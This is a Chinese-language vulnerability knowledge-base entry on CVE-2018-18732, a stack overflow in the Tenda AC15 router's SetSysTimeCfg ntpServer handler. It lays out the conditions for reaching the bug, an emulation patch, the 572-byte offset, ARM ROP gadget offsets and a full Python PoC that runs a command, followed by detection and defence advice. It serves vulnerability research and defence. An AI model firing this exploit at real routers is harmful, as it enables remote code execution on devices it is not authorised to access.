---
id: binary-pwn-stack-tenda-ac15-setsystimecfg-ntpserver-arm-rop
title: Tenda AC15 httpd SetSysTimeCfg ntpServer 栈溢出：timeType=sync + CommitCfm 恒真，模拟环境补丁绕过 cfm_socket 缺失的条件三，偏移 572 接 ARM ROP（CVE-2018-18732）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-setsystimecfg-ntpserver-arm-rop
tags:
- iot
- router
- tenda
- httpd
- stack-overflow
- arm
- uclibc
- rop
- cve
cve:
- CVE-2018-18732
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T09:14:22+08:00'
  notes: 已对照原文并核图61：条件1 timeType=sync、条件2 CommitCfm 恒真、条件3 atoi(GetValue(sys.timesyn))==1 依赖 cfm 服务（/var/cfm_socket connect 失败时 SetValue 返回 0），原文 patch 条件后 strcpy(&v16[3], ntpServer) 溢出，偏移 572 与 exp 一致；与 SetPptp/addWifi 卡同 gadget 但入口/条件/偏移/CVE 不同，dedup_review 理由成立；未验证：未运行 PoC
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-setsystimecfg-ntpserver-arm-rop/
draft: false
kb_aliases:
- CVE-2018-18732
- Tenda AC15 SetSysTimeCfg
- fromSetSysTime
- ntpServer 溢出
- /goform/SetSysTimeCfg
- cfm_socket 条件绕过
---

## 一句话结论

Tenda AC15 的 `fromSetSysTime` 处理 `/goform/SetSysTimeCfg` 时把 `ntpServer` 参数复制进固定栈缓冲区且不限长：流入溢出点需同时满足三个条件——`timeType=sync`、`CommitCfm` 恒返回 1、以及 `SetValue/GetValue` 成功；qemu 模拟时因 `/var/cfm_socket` 服务未启动第三个条件不成立，原文用 IDA 直接补丁该条件后，以 `ntpServer` 偏移 572 覆盖返回地址，套 ARM ret2libc 模板执行命令。

## 原理

- **入口与条件**：`/goform/SetSysTimeCfg` → `fromSetSysTime`。到达 `ntpServer` 溢出点需满足三个条件：
  1. `timeType` 字段设为 `sync`（进入同步分支）；
  2. `CommitCfm` 函数实现上必定返回 1（恒真）；
  3. `SetValue`/`GetValue` 调用成功——真实固件依赖 cfm 服务，模拟环境里 `connect(/var/cfm_socket)` 失败（`/var/cfm_socket` 相关服务未启动），返回值被置 0，无法进入溢出点。
- **模拟环境的处理**：原文为复现方便，直接在 IDA 中修改条件 3 的判断（patch 分支放行），从而到达溢出点；这是在模拟环境中的调试手段，真实设备上若 cfm 服务正常则条件 3 可满足。
- **溢出**：`ntpServer` 被复制进栈缓冲区，无长度检查；原文实测返回地址偏移 572。
- **控制流**：同系列 uClibc ret2libc——`libc_base = puts_addr - 0x35cd4`，`gadget1 = libc_base + 0x18298`（`pop {r3, pc}`）、`gadget2 = libc_base + 0x40cb8`（`mov r0, sp; blx r3`）、`p32(gadget1)+p32(system)+p32(gadget2)+cmd`。
- **ARM/Thumb 细节**：PC 从栈弹出时 bit0 写入 CPSR.T，Thumb 目标必要时地址 +1。

## 触发条件

- 目标为 Tenda AC15（原文复现固件 V15.03.1.16 场景）；`/goform/SetSysTimeCfg` 路由可达。
- 表单 `timeType=sync`；真实设备上 cfm 服务（`/var/cfm_socket`）正常运行以满足条件 3；qemu 模拟环境需 patch 条件 3。
- httpd 无 canary 或该路径不受保护；uClibc 版本与原文一致或可重算偏移。
- 请求体按字节串发送，避免表单编码截断二进制 payload。

## 利用步骤

1. qemu-user chroot 模拟固件（patch 死循环 + br0），或使用真实设备。
2. IDA 定位 `fromSetSysTime`：确认三个条件的判断位置；模拟环境下把条件 3（`SetValue` 返回值/`connect(/var/cfm_socket)` 结果）patch 为放行。
3. 用递增长度测 `ntpServer` 返回地址偏移（572）。
4. 计算 libc 基址与 gadget：`puts_addr - 0x35cd4`、+0x18298、+0x40cb8、system 偏移 0x5a270（样本）。
5. 构造 `b"a"*572 + p32(gadget1) + p32(system) + p32(gadget2) + cmd`，POST `/goform/SetSysTimeCfg`，字段 `timeType=sync`、`ntpServer=payload`。
6. 验证 `echo hello bkbqwq` 执行；gdb 确认返回地址覆盖与 `blx r3` 命中 `system`。

## PoC

```python
import requests
from pwn import *

url = "http://192.168.72.140/goform/SetSysTimeCfg"
cmd = b"echo hello bkbqwq"
libc_base = 0x40a25cd4 - 0x35cd4
gadget1 = libc_base + 0x18298          # pop {r3, pc}
gadget2 = libc_base + 0x40cb8          # mov r0, sp; blx r3
system_addr = libc_base + 0x5a270

payload = b"a"*572 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
data = {"timeType": "sync", "ntpServer": payload}
requests.post(url=url, cookies={"password": "12345"}, data=data)
```

```text
条件 3 的调试与 patch：fromSetSysTime 中 SetValue/GetValue 依赖 cfm 服务；
模拟环境 connect(/var/cfm_socket) 失败 → SetValue 返回值被置 0；
原文在 IDA 中修改该条件判断后到达偏移 572 的溢出点并成功执行命令。
```

## 变体与关联

- 关联：同器件同模板的其他入口——[[binary-pwn-stack-tenda-ac15-setpptpservercfg-startip-endip-arm-rop]]、[[binary-pwn-stack-tenda-ac15-addwifimacfilter-deviceid-devicemac-arm-rop]]、[[binary-pwn-stack-tenda-ac15-r7webssecurityhandler-cookie-password-sscanf-arm-rop]]、[[binary-pwn-stack-tenda-ac15-setmacfiltercfg-devicelist-strcpy-arm-rop]]。
- 关联：cfm 服务/`/var/cfm_socket` 的启动与依赖属于固件模拟环境差异；qemu 模拟方法见 [[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]。
- 变体：真实设备可尝试启动 cfm/cfmd 服务满足条件 3，避免 patch；其他时间同步字段可能有同类无长度复制。
- 边界：条件 3 不满足时无法自然触发；固件版本不同需重测偏移。

## 检测与防御

- 检测：`/goform/SetSysTimeCfg` 请求中 `ntpServer` 超长（数百字节、含地址/命令串）；`timeType=sync` 且字段异常；httpd 崩溃/重启。
- 防御：升级修复固件；管理面限制来源并强认证；对 `ntpServer` 做域名/IP 格式与长度校验；httpd 降权、开启 canary/PIE。
